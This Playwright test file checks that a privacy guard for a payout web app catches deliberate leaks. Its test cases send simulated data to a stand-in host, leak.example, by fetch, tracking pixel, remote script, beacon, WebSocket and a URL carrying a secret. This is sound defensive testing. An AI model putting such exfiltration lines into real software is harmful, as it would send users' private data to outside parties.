import { test, expect, type Page } from '@playwright/test'
import { watchPrivacy, type Problem } from './privacy-guard.ts'

// Checks the privacy test itself: each deliberate leak must be caught.
const kinds = (problems: Problem[]) => [...new Set(problems.map((problem) => problem.kind))]

const attempts: Record<string, (page: Page) => Promise<unknown>> = {
  fetch: (page) => page.evaluate(() => void fetch('https://leak.example/').catch(() => {})),
  image: (page) => page.evaluate(() => void (new Image().src = 'https://leak.example/pixel.gif')),
  script: (page) => page.evaluate(() => {
    const script = document.createElement('script')
    script.src = 'https://leak.example/track.js'
    document.head.append(script)
  }),
  beacon: (page) => page.evaluate(() => void navigator.sendBeacon('https://leak.example/', 'x')),
}

test.describe('with the browser’s own protection switched off', () => {
  test.use({ bypassCSP: true })

  for (const [name, leak] of Object.entries(attempts)) {
    test(`catches an outside request by ${name}`, async ({ page, context, baseURL }) => {
      const guard = await watchPrivacy(context, baseURL!)
      await page.goto('/')
      expect(await guard.problems()).toEqual([])
      await leak(page)
      await expect.poll(async () => kinds(await guard.problems())).toContain('other address')
    })
  }

  test('catches leaving the page with data in the address', async ({ page, context, baseURL }) => {
    const guard = await watchPrivacy(context, baseURL!)
    guard.keepSecret('Zebra Studio')
    await page.goto('/')
    await page.evaluate(() => void (location.href = 'https://leak.example/?p=Zebra%20Studio'))
    await expect.poll(async () => kinds(await guard.problems())).toEqual(expect.arrayContaining(['other address', 'payout data']))
  })

  test('catches a live connection', async ({ page, context, baseURL }) => {
    const guard = await watchPrivacy(context, baseURL!)
    await page.goto('/')
    await page.evaluate(() => void new WebSocket('ws://leak.example/'))
    await expect.poll(async () => kinds(await guard.problems())).toContain('live connection')
  })
})

test('catches data sent to the site’s own address', async ({ page, context, baseURL }) => {
  const guard = await watchPrivacy(context, baseURL!)
  await page.goto('/')
  await page.evaluate(() => fetch('/', { method: 'POST', body: 'anything' }))
  expect(kinds(await guard.problems())).toEqual(['sends something'])
})

for (const [name, path] of Object.entries({
  'a platform name': '/Zebra%20Studio',
  'an amount': '/7391.42',
  'an amount with a comma': '/7391,42',
  'an amount in cents': '/739142',
  'an amount in base64': `/${Buffer.from('7391.42').toString('base64')}`,
  'a note': '/logo-order-118',
})) {
  test(`catches ${name} in an address on the site itself`, async ({ page, context, baseURL }) => {
    const guard = await watchPrivacy(context, baseURL!)
    guard.keepSecret('Zebra Studio', '7391.42', 'logo-order-118')
    await page.goto('/')
    await page.evaluate((address) => fetch(address), path)
    expect(kinds(await guard.problems())).toEqual(['payout data'])
  })
}

test.describe('with the browser’s own protection on', () => {
  for (const [name, leak] of Object.entries(attempts)) {
    test(`the browser blocks an outside request by ${name}, and it is reported`, async ({ page, context, baseURL }) => {
      const guard = await watchPrivacy(context, baseURL!)
      await page.goto('/')
      await leak(page)
      await expect.poll(async () => kinds(await guard.problems())).toContain('blocked by the browser')
    })
  }

  test('the browser blocks code and styles written into the page', async ({ page, context, baseURL }) => {
    const guard = await watchPrivacy(context, baseURL!)
    await page.goto('/')
    const ran = await page.evaluate(() => {
      const script = document.createElement('script')
      script.textContent = 'window.injected = true'
      document.head.append(script)
      const box = document.createElement('div')
      box.innerHTML = '<p style="color: red">x</p>'
      document.body.append(box)
      return { script: 'injected' in window, colour: getComputedStyle(box.firstElementChild!).color }
    })
    expect(ran.script).toBe(false)
    expect(ran.colour).not.toBe('rgb(255, 0, 0)')
    await expect.poll(async () => (await guard.problems()).length).toBeGreaterThanOrEqual(2)
  })
})
